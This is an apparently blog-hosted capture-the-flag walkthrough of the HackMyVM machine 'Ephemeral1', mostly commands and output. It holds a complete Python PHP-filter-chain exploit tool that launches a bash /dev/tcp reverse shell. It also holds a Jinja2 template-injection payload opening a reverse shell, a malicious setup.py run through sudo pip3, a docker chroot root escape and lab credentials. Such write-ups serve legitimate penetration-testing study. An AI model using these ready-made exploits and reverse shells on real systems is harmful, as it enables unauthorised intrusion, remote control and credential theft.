---
date: 2025-02-16T23:42:30+08:00
title : 'HackMyVM-Ephemeral1'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.1.88 -p 21,22,80 -o nmapscan/nmap_tcp

PORT   STATE SERVICE VERSION
21/tcp open  ftp     vsftpd 3.0.3
22/tcp open  ssh     OpenSSH 8.2p1 Ubuntu 4ubuntu0.4 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey:
|   3072 0a:0d:44:3c:38:8f:c0:6d:5d:72:18:e6:d9:12:3e:57 (RSA)
|   256 4d:7d:ba:6f:a9:88:ea:a2:34:3a:6a:0c:3a:27:1c:d5 (ECDSA)
|_  256 74:36:bf:af:8a:53:0a:c1:7f:ca:2e:a1:5c:c5:25:ad (ED25519)
80/tcp open  http    Apache httpd 2.4.41 ((Ubuntu))
|_http-title: AutoWash - Car Wash Website Template
|_http-server-header: Apache/2.4.41 (Ubuntu)
MAC Address: 08:00:27:1A:64:76 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OSs: Unix, Linux; CPE: cpe:/o:linux:linux_kernel

$ gobuster dir -u http://192.168.1.88/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -x html,php,txt,zip --random-agent
/.php                 (Status: 403) [Size: 277]
/index.html           (Status: 200) [Size: 39494]
/about.html           (Status: 200) [Size: 18464]
/contact.html         (Status: 200) [Size: 15151]
/blog.html            (Status: 200) [Size: 20094]
/img                  (Status: 301) [Size: 310] [--> http://192.168.1.88/img/]
/.html                (Status: 403) [Size: 277]
/mail                 (Status: 301) [Size: 311] [--> http://192.168.1.88/mail/]
/service.html         (Status: 200) [Size: 16853]
/css                  (Status: 301) [Size: 310] [--> http://192.168.1.88/css/]
/team.html            (Status: 200) [Size: 18605]
/lib                  (Status: 301) [Size: 310] [--> http://192.168.1.88/lib/]
/js                   (Status: 301) [Size: 309] [--> http://192.168.1.88/js/]
/cd                   (Status: 301) [Size: 309] [--> http://192.168.1.88/cd/]
/location.html        (Status: 200) [Size: 14685]
/price                (Status: 301) [Size: 312] [--> http://192.168.1.88/price/]
/price.html           (Status: 200) [Size: 14635]
/prices               (Status: 301) [Size: 313] [--> http://192.168.1.88/prices/]
/LICENSE.txt          (Status: 200) [Size: 1309]
/single.html          (Status: 200) [Size: 48856]
/booking.html         (Status: 200) [Size: 14677]
/.html                (Status: 403) [Size: 277]
/.php                 (Status: 403) [Size: 277]
/phpsysinfo.php       (Status: 200) [Size: 69669]
/server-status        (Status: 403) [Size: 277]

http://192.168.1.88/phpsysinfo.php
```

给了一个用户 webmaster

```text
$ feroxbuster -u http://192.168.1.88/ -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
200      GET      125l      806w    65020c http://192.168.1.88/img/blog-2.jpg
200      GET        0l        0w        0c http://192.168.1.88/lib/waypoints/links.php
200      GET        1l        1w     1360c http://192.168.1.88/lib/flaticon/backup.txt
200      GET        1l       38w     2303c http://192.168.1.88/lib/easing/easing.min.js
200      GET     1579l     2856w    25427c http://192.168.1.88/lib/animate/animate.css
200      GET      168l      960w     4092c http://192.168.1.88/lib/easing/easing.js
200      GET      650l     2002w    56655c http://192.168.1.88/lib/flaticon/license/license.pdf
301      GET        9l       28w      310c http://192.168.1.88/img => http://192.168.1.88/img/
200      GET       78l      460w    35288c http://192.168.1.88/img/blog-3.jpg
200      GET        6l       47w     4281c http://192.168.1.88/img/testimonial-4.jpg
200      GET       15l      116w     9206c http://192.168.1.88/img/post-2.jpg
200      GET       19l      116w     7958c http://192.168.1.88/img/post-4.jpg
200      GET      241l     1306w   111758c http://192.168.1.88/img/carousel-1.jpg
200      GET       73l      388w    29305c http://192.168.1.88/img/team-3.jpg
200      GET       84l      436w    33981c http://192.168.1.88/img/team-4.jpg
301      GET        9l       28w      311c http://192.168.1.88/mail => http://192.168.1.88/mail/
200      GET       65l      166w     2598c http://192.168.1.88/mail/contact.js
200      GET        1l      245w    14877c http://192.168.1.88/mail/jqBootstrapValidation.min.js
500      GET        0l        0w        0c http://192.168.1.88/mail/contact.php
200      GET      291l      705w    15151c http://192.168.1.88/contact.html
200      GET      377l      893w    18464c http://192.168.1.88/about.html
301      GET        9l       28w      310c http://192.168.1.88/css => http://192.168.1.88/css/
200      GET     2056l     3970w    38262c http://192.168.1.88/css/style.css
200      GET      366l      857w    18605c http://192.168.1.88/team.html
301      GET        9l       28w      310c http://192.168.1.88/lib => http://192.168.1.88/lib/
200      GET      379l     1032w    20094c http://192.168.1.88/blog.html
200      GET      767l     1986w    39494c http://192.168.1.88/index.html
200      GET      293l      687w    14677c http://192.168.1.88/booking.html
200      GET       11l      188w    16964c http://192.168.1.88/lib/animate/animate.min.css
301      GET        9l       28w      309c http://192.168.1.88/js => http://192.168.1.88/js/
200      GET      130l      236w     3347c http://192.168.1.88/js/main.js
200      GET      296l     1708w   148853c http://192.168.1.88/img/about.jpg
200      GET        7l      158w     9028c http://192.168.1.88/lib/waypoints/waypoints.min.js
200      GET        7l      279w    42766c http://192.168.1.88/lib/owlcarousel/owl.carousel.min.js
200      GET       23l      172w     1090c http://192.168.1.88/lib/owlcarousel/LICENSE
200      GET     3275l     9533w    85368c http://192.168.1.88/lib/owlcarousel/owl.carousel.js
200      GET      758l     2363w    48856c http://192.168.1.88/single.html
200      GET      101l      553w    40061c http://192.168.1.88/img/team-2.jpg
301      GET        9l       28w      309c http://192.168.1.88/cd => http://192.168.1.88/cd/
200      GET       86l      492w    39976c http://192.168.1.88/img/blog-1.jpg
200      GET       11l       56w     2406c http://192.168.1.88/lib/counterup/counterup.min.js
200      GET       52l      421w    31803c http://192.168.1.88/img/team-1.jpg
200      GET      199l     1296w   122966c http://192.168.1.88/img/carousel-2.jpg
200      GET       50l      141w     1303c http://192.168.1.88/lib/owlcarousel/assets/owl.theme.default.css
200      GET        6l       64w     2936c http://192.168.1.88/lib/owlcarousel/assets/owl.carousel.min.css
200      GET       50l      141w     1301c http://192.168.1.88/lib/owlcarousel/assets/owl.theme.green.css
200      GET        6l       41w      936c http://192.168.1.88/lib/owlcarousel/assets/owl.theme.green.min.css
200      GET      170l      431w     4028c http://192.168.1.88/lib/owlcarousel/assets/owl.carousel.css
200      GET       35l      179w     5340c http://192.168.1.88/lib/owlcarousel/assets/ajax-loader.gif
200      GET        6l       41w      936c http://192.168.1.88/lib/owlcarousel/assets/owl.theme.default.min.css
200      GET       20l      133w     8179c http://192.168.1.88/lib/owlcarousel/assets/owl.video.play.png
200      GET       15l       85w     6525c http://192.168.1.88/img/testimonial-2.jpg
200      GET       20l      106w     7346c http://192.168.1.88/img/testimonial-3.jpg
200      GET       16l       66w     5067c http://192.168.1.88/img/testimonial-1.jpg
301      GET        9l       28w      312c http://192.168.1.88/price => http://192.168.1.88/price/
200      GET      290l      682w    14635c http://192.168.1.88/price.html
200      GET      767l     1986w    39494c http://192.168.1.88/
200      GET       60l      142w     1898c http://192.168.1.88/lib/flaticon/font/_flaticon.scss
200      GET      505l     1169w    19517c http://192.168.1.88/lib/flaticon/font/flaticon.html
301      GET        9l       28w      313c http://192.168.1.88/prices => http://192.168.1.88/prices/
200      GET        0l        0w        0c http://192.168.1.88/prices/filedownload.php
200      GET       15l       91w     7289c http://192.168.1.88/lib/flaticon/font/Flaticon.woff2
200      GET      113l      486w     9604c http://192.168.1.88/lib/flaticon/font/Flaticon.ttf
200      GET      113l      489w     9790c http://192.168.1.88/lib/flaticon/font/Flaticon.eot
200      GET       12l       90w     8879c http://192.168.1.88/lib/flaticon/font/Flaticon.woff
200      GET      204l     4563w    39738c http://192.168.1.88/lib/flaticon/font/Flaticon.svg
200      GET       18l       83w     5996c http://192.168.1.88/img/post-1.jpg
200      GET      469l     2466w   189485c http://192.168.1.88/img/single.jpg
200      GET      319l     1812w   123171c http://192.168.1.88/img/page-header.jpg
200      GET       20l       98w     7813c http://192.168.1.88/img/post-5.jpg
200      GET       16l       84w     7150c http://192.168.1.88/img/post-3.jpg
200      GET       18l       76w     6428c http://192.168.1.88/img/user.jpg
200      GET       31l      194w     1311c http://192.168.1.88/LICENSE.txt
200      GET      770l     4075w    69669c http://192.168.1.88/phpsysinfo.php
```

找到一个敏感的 .php

```text
http://192.168.1.88/prices/filedownload.php

$ ffuf -w /usr/share/seclists/Discovery/Web-Content/burp-parameter-names.txt -u http://192.168.1.88/prices/filedownload.php?FUZZ=../../../../../etc/passwd -fs 0
AssignmentForm          [Status: 200, Size: 3091, Words: 40, Lines: 54, Duration: 1289ms]

$ curl 'http://192.168.1.88/prices/filedownload.php?AssignmentForm=../../../../../etc/passwd' 2>/dev/null | grep sh
root:x:0:0:root:/root:/bin/bash
kevin:x:1000:1000:kevin,,,:/home/kevin:/bin/bash
sshd:x:128:65534::/run/sshd:/usr/sbin/nologin
jane:x:1001:1001:,,,:/home/jane:/bin/bash
donald:x:1004:1004::/home/donald:/bin/rbash
randy:x:1002:1002:,,,:/home/randy:/bin/bash

$ python re/php-filter-reverse.py -f filedownload.php 'http://192.168.1.88/prices/filedownload.php?AssignmentForm='
Decoded content:
<?php
   $file = $_GET['AssignmentForm'];
   if(isset($file))
   {
       include("$file");
   }
   else
   {
       include("index.php");
   }
   ?>

$ python re/php-filter-reverse.py -r 192.168.1.32 1234 'http://192.168.1.88/prices/filedownload.php?AssignmentForm='
Sending reverse shell to 192.168.1.32:1234

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.88] 60262
bash: cannot set terminal process group (691): Inappropriate ioctl for device
bash: no job control in this shell
www-data@ephemeral:/var/www/html/prices$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@ephemeral:/var/www/html/private_html$ ss -alpt
State        Recv-Q       Send-Q               Local Address:Port                 Peer Address:Port       Process
LISTEN       0            4096                     127.0.0.1:34013                     0.0.0.0:*
LISTEN       0            70                       127.0.0.1:33060                     0.0.0.0:*
LISTEN       0            151                      127.0.0.1:mysql                     0.0.0.0:*
LISTEN       0            4096                 127.0.0.53%lo:domain                    0.0.0.0:*
LISTEN       0            128                        0.0.0.0:ssh                       0.0.0.0:*
LISTEN       0            5                        127.0.0.1:ipp                       0.0.0.0:*
LISTEN       0            511                              *:http                            *:*
LISTEN       0            32                               *:ftp                             *:*
LISTEN       0            128                           [::]:ssh                          [::]:*
LISTEN       0            5                            [::1]:ipp                          [::]:*
www-data@ephemeral:/var/www/html/private_html$ ss -tunlp
Netid    State     Recv-Q    Send-Q                             Local Address:Port        Peer Address:Port   Process
udp      UNCONN    0         0                                        0.0.0.0:631              0.0.0.0:*
udp      UNCONN    0         0                                        0.0.0.0:37651            0.0.0.0:*
udp      UNCONN    0         0                                  127.0.0.53%lo:53               0.0.0.0:*
udp      UNCONN    0         0                                        0.0.0.0:5353             0.0.0.0:*
udp      UNCONN    0         0            [fe80::9b39:3629:67a8:ce94]%enp0s17:546                 [::]:*
udp      UNCONN    0         0                                           [::]:48854               [::]:*
udp      UNCONN    0         0                                           [::]:5353                [::]:*
tcp      LISTEN    0         4096                                   127.0.0.1:34013            0.0.0.0:*
tcp      LISTEN    0         70                                     127.0.0.1:33060            0.0.0.0:*
tcp      LISTEN    0         151                                    127.0.0.1:3306             0.0.0.0:*
tcp      LISTEN    0         4096                               127.0.0.53%lo:53               0.0.0.0:*
tcp      LISTEN    0         128                                      0.0.0.0:22               0.0.0.0:*
tcp      LISTEN    0         5                                      127.0.0.1:631              0.0.0.0:*
tcp      LISTEN    0         511                                            *:80                     *:*
tcp      LISTEN    0         32                                             *:21                     *:*
tcp      LISTEN    0         128                                         [::]:22                  [::]:*
tcp      LISTEN    0         5                                          [::1]:631                 [::]:*

www-data@ephemeral:/etc/mysql$ ls -la
total 44
drwxr-xr-x   4 root root  4096 Mar 15  2022 .
drwxr-xr-x 134 root root 12288 Mar 18  2022 ..
-rw-r--r--   1 root root    49 Mar 15  2022 .my.cnf
drwxr-xr-x   2 root root  4096 Feb 23  2022 conf.d
-rwxr-xr-x   1 root root   120 Jan 28  2022 debian-start
-rw-------   1 root root   317 Mar 15  2022 debian.cnf
lrwxrwxrwx   1 root root    24 Mar 14  2022 my.cnf -> /etc/alternatives/my.cnf
-rw-r--r--   1 root root   839 Aug  3  2016 my.cnf.fallback
-rw-r--r--   1 root root   682 Aug 19  2021 mysql.cnf
drwxr-xr-x   2 root root  4096 Mar 15  2022 mysql.conf.d

www-data@ephemeral:/etc/mysql$ cat .my.cnf
[client]
user=root
password=RanDydBPa$$w0rd0987

www-data@ephemeral:/etc/mysql$ mysql -u root -p
Enter password: RanDydBPa$$w0rd0987
mysql> show databases;
+--------------------+
| Database           |
+--------------------+
| ephemeral_users    |
| information_schema |
| mysql              |
| performance_schema |
| sys                |
+--------------------+
5 rows in set (0.03 sec)
mysql> show tables;
+---------------------------+
| Tables_in_ephemeral_users |
+---------------------------+
| ephemeral_users           |
+---------------------------+
1 row in set (0.00 sec)
mysql> select * from ephemeral_users;
+--------+------------------------------------------+
| user   | password                                 |
+--------+------------------------------------------+
| kevin  | a7f30291fe998b2f188678090b40d8307ffdeddd |
| donald | 603ebcdd05c78c0a635b7b0846ef8ad5758b6d7c |
| jane   | 84f66bc55f616fe45b4d996896e4c9e4121264ef |
| randy  | d1b10494107b459a80df1e1d5b9b62bd0b24a1ce |
+--------+------------------------------------------+
4 rows in set (0.01 sec)
```

跑一下 rockyou

```text
kevin:jameskevingilmerjr
donald:24donaldson
jane:!pass_word
randy:!password!23

$ ssh kevin@192.168.1.88
kevin@192.168.1.88's password: jameskevingilmerjr
kevin@ephemeral:~$ id
uid=1000(kevin) gid=1000(kevin) groups=1000(kevin),46(plugdev),120(lpadmin)
kevin@ephemeral:~$ sudo -l
Matching Defaults entries for kevin on ephemeral:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User kevin may run the following commands on ephemeral:
    (donald) PASSWD: /usr/bin/pip3 install *
kevin@ephemeral:~$ echo 'import os,pty,socket;s=socket.socket();s.connect(("192.168.1.32",9999));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("bash")' > setup.py
kevin@ephemeral:~$ mkdir -p /tmp/exp
kevin@ephemeral:~$ mv setup.py /tmp/exp/
kevin@ephemeral:~$ sudo -u donald /usr/bin/pip3 install /tmp/exp/
Processing /tmp/exp

$ nc -lvnp 9999
listening on [any] 9999 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.88] 40160
donald@ephemeral:/tmp/pip-req-build-kh090mfp$ id
uid=1004(donald) gid=1004(donald) groups=1004(donald)
```

先建个公私钥对方便操作

```text
donald@ephemeral:~$ ssh-keygen -t rsa
donald@ephemeral:~$ mv .ssh/id_rsa.pub .ssh/authorized_keys

$ ssh -i id_rsa donald@192.168.1.88
donald@ephemeral:~$ id
-rbash: /usr/lib/command-not-found: restricted: cannot specify `/' in command names
```

可以看到这里的 bash 环境有问题

```text
$ ssh -i id_rsa donald@192.168.1.88 -t "bash --noprofile"
donald@ephemeral:~$ id
uid=1004(donald) gid=1004(donald) groups=1004(donald)

donald@ephemeral:~$ cat mypass.txt
FjqSy9KKWgSdc65usJ7yoPNIokz
donald@ephemeral:~$ cat note.txt
Hey Donald this is your system administrator. I left your new password in your home directory.
Just remember to decode it.

nORMAniAntIcINacKLAi
donald@ephemeral:~$ sudo -l
[sudo] password for donald: nORMAniAntIcINacKLAi

Matching Defaults entries for donald on ephemeral:
    env_reset, mail_badpass,
    secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin

User donald may run the following commands on ephemeral:
    (jane) PASSWD: /usr/local/bin/addKeys.sh

donald@ephemeral:~$ cat /usr/local/bin/addKeys.sh
#!/bin/bash

/usr/bin/rm -rf /dev/shm/id_rsa.pub
/usr/bin/rm -rf /dev/shm/id_rsa

/usr/bin/ssh-keygen -q -t rsa -N '' -f /dev/shm/id_rsa

/bin/echo "Keys Added!"

/usr/bin/rm -rf /home/jane/.ssh/

/bin/echo "Directory Deleted!"

/usr/bin/mkdir /home/jane/.ssh/

/bin/echo ".ssh Directory Created!"

/usr/bin/cp /dev/shm/id_rsa.pub /home/jane/.ssh/authorized_keys

/bin/echo "Keys Copied."

/usr/bin/chmod 600 /home/jane/.ssh/authorized_keys

/bin/echo "Permissions Changed!"

/usr/bin/rm -rf /dev/shm/id_rsa
/usr/bin/rm -rf /dev/shm/id_rsa.pub

/bin/echo "Keys Removed!"
```

把自己的公钥写到目标机器上

```text
donald@ephemeral:~$ cat a
ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABgQCjruVciGcDfx...KO4yk24ws= dingtom@dingtom
```

进行竞争

```text
$ ssh jane@192.168.1.88
jane@ephemeral:~$ id
uid=1001(jane) gid=1001(jane) groups=1001(jane)

www-data@ephemeral:/var/www/html/private_html$ cat app.py
from flask import Flask, request
from jinja2 import Environment

app = Flask(__name__)
Jinja2 = Environment()

@app.route("/page")
def page():

    name = request.values.get('name')


    output = Jinja2.from_string('Welcome ' + name + '!').render()


    return output

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=5000)

jane@ephemeral:~$ sudo -u randy /usr/bin/python3 /var/www/html/private_html/app.py
 * Serving Flask app 'app' (lazy loading)
 * Environment: production
   WARNING: This is a development server. Do not use it in a production deployment.
   Use a production WSGI server instead.
 * Debug mode: off
 * Running on all addresses.
   WARNING: This is a development server. Do not use it in a production deployment.
 * Running on http://192.168.1.88:5000/ (Press CTRL+C to quit)
```

访问

```text
http://192.168.1.88:5000/page?name={{%20self.__init__.__globals__.__builtins__.__import__(%27os%27).popen(%27bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.1.32%2F1234%200%3E%261%22%27).read()}}

$ nc -lvnp 1234
listening on [any] 1234 ...
connect to [192.168.1.32] from (UNKNOWN) [192.168.1.88] 60264
randy@ephemeral:~$ cat user.txt
68fef287012c99bf6df47fd97484748f

randy@ephemeral:~$ docker run -v /:/mnt --rm -it alpine chroot /mnt sh
# id
uid=0(root) gid=0(root) groups=0(root),1(daemon),2(bin),3(sys),4,6(disk),10(uucp),11,20(dialout),26(tape),27(sudo)
root@c76c3c799b67:~# cat root.txt
8e77a69cc53f51e6f2a03e7e2d9c2219
```

---

```text
$ cat re/php-filter-reverse.py
import argparse
import requests
import base64
from urllib.parse import quote

def build_file_url(base_url, filename):
    payload = f"php://filter/read=convert.base64-encode/resource={filename}"
    return f"{base_url}{quote(payload)}"

def build_reverse_shell_url(base_url, ip, port):
    payload_template = (
        "php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|convert.iconv.UTF8.UTF7|"
        "convert.iconv.UTF8.UTF16|convert.iconv.WINDOWS-1258.UTF32LE|convert.iconv.ISIRI3342.ISO-IR-157|"
        "convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.ISO2022KR.UTF16|"
        "convert.iconv.L6.UCS2|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|"
        "convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.IBM932.SHIFT_JISX0213|"
        "convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L5.UTF-32|"
        "convert.iconv.ISO88594.GB13000|convert.iconv.BIG5.SHIFT_JISX0213|convert.base64-decode|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.851.UTF-16|convert.iconv.L1.T.618BIT|"
        "convert.iconv.ISO-IR-103.850|convert.iconv.PT154.UCS4|convert.base64-decode|convert.base64-encode|"
        "convert.iconv.UTF8.UTF7|convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2|convert.base64-decode|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|"
        "convert.iconv.GBK.SJIS|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|"
        "convert.iconv.PT.UTF32|convert.iconv.KOI8-U.IBM-932|convert.base64-decode|convert.base64-encode|"
        "convert.iconv.UTF8.UTF7|convert.iconv.ISO88594.UTF16|convert.iconv.IBM5347.UCS4|"
        "convert.iconv.UTF32BE.MS936|convert.iconv.OSF00010004.T.61|convert.base64-decode|convert.base64-encode|"
        "convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|"
        "convert.iconv.CSA_T500-1983.UCS-2BE|convert.iconv.MIK.UCS2|convert.base64-decode|convert.base64-encode|"
        "convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|"
        "convert.iconv.MS932.MS936|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|"
        "convert.iconv.JS.UNICODE|convert.iconv.L4.UCS2|convert.iconv.UCS-2.OSF00030010|"
        "convert.iconv.CSIBM1008.UTF32BE|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|"
        "convert.iconv.CP861.UTF-16|convert.iconv.L4.GB13000|convert.iconv.BIG5.JOHAB|convert.iconv.CP950.UTF16|"
        "convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.INIS.UTF16|"
        "convert.iconv.CSIBM1133.IBM943|convert.iconv.GBK.BIG5|convert.base64-decode|convert.base64-encode|"
        "convert.iconv.UTF8.UTF7|convert.iconv.851.UTF-16|convert.iconv.L1.T.618BIT|convert.base64-decode|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|convert.iconv.CSIBM1161.IBM-932|"
        "convert.iconv.MS932.MS936|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|"
        "convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.base64-decode|convert.base64-encode|"
        "convert.iconv.UTF8.UTF7|convert.iconv.CP861.UTF-16|convert.iconv.L4.GB13000|convert.iconv.BIG5.JOHAB|"
        "convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.UTF8.UTF16LE|"
        "convert.iconv.UTF8.CSISO2022KR|convert.iconv.UCS2.UTF8|convert.iconv.8859_3.UCS2|convert.base64-decode|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.PT.UTF32|convert.iconv.KOI8-U.IBM-932|"
        "convert.iconv.SJIS.EUCJP-WIN|convert.iconv.L10.UCS4|convert.base64-decode|convert.base64-encode|"
        "convert.iconv.UTF8.UTF7|convert.iconv.CP367.UTF-16|convert.iconv.CSIBM901.SHIFT_JISX0213|"
        "convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.PT.UTF32|"
        "convert.iconv.KOI8-U.IBM-932|convert.iconv.SJIS.EUCJP-WIN|convert.iconv.L10.UCS4|convert.base64-decode|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.UTF8.CSISO2022KR|convert.base64-decode|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.863.UTF-16|convert.iconv.ISO6937.UTF16LE|"
        "convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.864.UTF32|"
        "convert.iconv.IBM912.NAPLPS|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|"
        "convert.iconv.CP861.UTF-16|convert.iconv.L4.GB13000|convert.iconv.BIG5.JOHAB|convert.base64-decode|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|"
        "convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.INIS.UTF16|"
        "convert.iconv.CSIBM1133.IBM943|convert.iconv.GBK.BIG5|convert.base64-decode|convert.base64-encode|"
        "convert.iconv.UTF8.UTF7|convert.iconv.865.UTF16|convert.iconv.CP901.ISO6937|convert.base64-decode|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP-AR.UTF16|convert.iconv.8859_4.BIG5HKSCS|"
        "convert.iconv.MSCP1361.UTF-32LE|convert.iconv.IBM932.UCS-2BE|convert.base64-decode|convert.base64-encode|"
        "convert.iconv.UTF8.UTF7|convert.iconv.L6.UNICODE|convert.iconv.CP1282.ISO-IR-90|"
        "convert.iconv.ISO6937.8859_4|convert.iconv.IBM868.UTF-16LE|convert.base64-decode|convert.base64-encode|"
        "convert.iconv.UTF8.UTF7|convert.iconv.L4.UTF32|convert.iconv.CP1250.UCS-2|convert.base64-decode|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|convert.iconv.CSIBM921.NAPLPS|"
        "convert.iconv.855.CP936|convert.iconv.IBM-932.UTF-8|convert.base64-decode|convert.base64-encode|"
        "convert.iconv.UTF8.UTF7|convert.iconv.8859_3.UTF16|convert.iconv.863.SHIFT_JISX0213|convert.base64-decode|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP1046.UTF16|convert.iconv.ISO6937.SHIFT_JISX0213|"        "convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CP1046.UTF32|"
        "convert.iconv.L6.UCS-2|convert.iconv.UTF-16LE.T.61-8BIT|convert.iconv.865.UCS-4LE|convert.base64-decode|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.MAC.UTF16|convert.iconv.L8.UTF16BE|"
        "convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.CSIBM1161.UNICODE|"
        "convert.iconv.ISO-IR-156.JOHAB|convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|"
        "convert.iconv.INIS.UTF16|convert.iconv.CSIBM1133.IBM943|convert.iconv.IBM932.SHIFT_JISX0213|"
        "convert.base64-decode|convert.base64-encode|convert.iconv.UTF8.UTF7|convert.iconv.SE2.UTF-16|"
        "convert.iconv.CSIBM1161.IBM-932|convert.iconv.MS932.MS936|convert.iconv.BIG5.JOHAB|convert.base64-decode|"
        "convert.base64-encode|convert.iconv.UTF8.UTF7|convert.base64-decode/resource=php://temp&"
        "cmd=bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F{ip}%2F{port}%200%3E%261%22"
    )
    return f"{base_url}{payload_template.format(ip=ip, port=port)}"

def main():
    parser = argparse.ArgumentParser(description='PHP Filter Exploit Tool')
    parser.add_argument('base_url', help='Base URL (e.g. http://example.com/path?parameter=)')

    group = parser.add_mutually_exclusive_group(required=True)
    group.add_argument('-f', '--file', help='File to read')
    group.add_argument('-r', '--reverse-shell', nargs=2, metavar=('IP', 'PORT'),
                      help='Reverse shell IP and PORT')

    args = parser.parse_args()

    try:
        if args.file:
            url = build_file_url(args.base_url, args.file)
            response = requests.get(url)
            if response.status_code == 200:
                try:
                    decoded = base64.b64decode(response.text).decode('utf-8')
                    print(f"Decoded content:\n{decoded}")
                except:
                    print(f"Raw response (not base64):\n{response.text}")
            else:
                print(f"Request failed with status code: {response.status_code}")

        elif args.reverse_shell:
            ip, port = args.reverse_shell
            url = build_reverse_shell_url(args.base_url, ip, port)
            print(f"Sending reverse shell to {ip}:{port}")
            response = requests.get(url)
            print(f"Request sent. Status code: {response.status_code}")

    except requests.exceptions.RequestException as e:
        print(f"Request error: {e}")
    except Exception as e:
        print(f"Error: {e}")

if __name__ == "__main__":
    main()
```

原页链接（显示文字与地址不同）

```text
http://192.168.1.88:5000/page?name=%7b%7b%20self.__init__.__globals__.__builtins__.__import__(%27os%27).popen(%27bash%20-c%20%22bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F192.168.1.32%2F1234%200%3E%261%22%27).read()%7d%7d
```
